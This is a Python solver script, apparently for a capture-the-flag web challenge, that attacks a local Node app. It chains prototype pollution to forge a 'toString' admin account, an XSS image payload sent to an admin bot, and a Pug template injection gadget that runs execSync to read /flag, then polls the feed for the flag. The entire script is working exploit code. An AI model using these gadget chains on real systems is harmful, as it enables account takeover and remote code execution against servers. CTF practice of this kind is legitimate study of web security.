#!/usr/bin/env python3
import json
import re
import time

import requests

BASE = "http://localhost:3000"

username = "solver"
password = "p"
poison = "letmein"

s = requests.Session()

print("waiting for the instance to come up")
for _ in range(30):
    try:
        s.get(BASE + "/feed", timeout=5)
        break
    except requests.RequestException:
        time.sleep(2)
else:
    print("couldn't reach the instance")
    raise SystemExit(1)

print(f"registering {username}")
s.post(BASE + "/register", data={"username": username, "password": password})
s.post(BASE + "/login", data={"username": username, "password": password})

print("polluting toString with a password and admin flag")
s.get(BASE + "/theme", params={"toString.password": poison, "toString.isAdmin": "1"})

print("logging in as toString to become a curator")
s.post(BASE + "/login", data={"username": "toString", "password": poison})

deploy = {
    "card": {
        "constructor": {
            "prototype": {
                "block": {
                    "type": "Text",
                    "line": "1; pug_html+=global.process.mainModule.constructor._load(\"child_process\").execSync(\"cat /flag\").toString();//",
                    "val": "x",
                }
            }
        }
    }
}

xss = (
    "fetch('/admin/publish',{method:'POST',credentials:'include',"
    "headers:{'Content-Type':'application/json'},body:"
    + json.dumps(json.dumps(deploy))
    + "})"
)
badge = '<img src=x onerror="' + xss.replace('"', "&quot;") + '">'
theme = {"badgeName": "valueOf", "valueOf": {"html": badge}}
report_url = f"/profile/{username}#theme=" + requests.utils.quote(json.dumps(theme))

print("sending the card to the bot")
r = s.post(BASE + "/report", json={"url": report_url})
print(f"{r.status_code} {r.text.strip()}")
if r.status_code != 200:
    print("the bot didn't accept the report")
    raise SystemExit(1)

print("watching /feed for the flag")
for _ in range(120):
    try:
        feed = s.get(BASE + "/feed", timeout=5).json()
    except requests.RequestException:
        time.sleep(1)
        continue
    m = re.search(r"nite\{[^}]+\}", json.dumps(feed))
    if m:
        print("flag:", m.group(0))
        raise SystemExit(0)
    if feed.get("error"):
        print("pug error:", feed["error"][:120])
    time.sleep(1)

print("gave up waiting")
raise SystemExit(1)
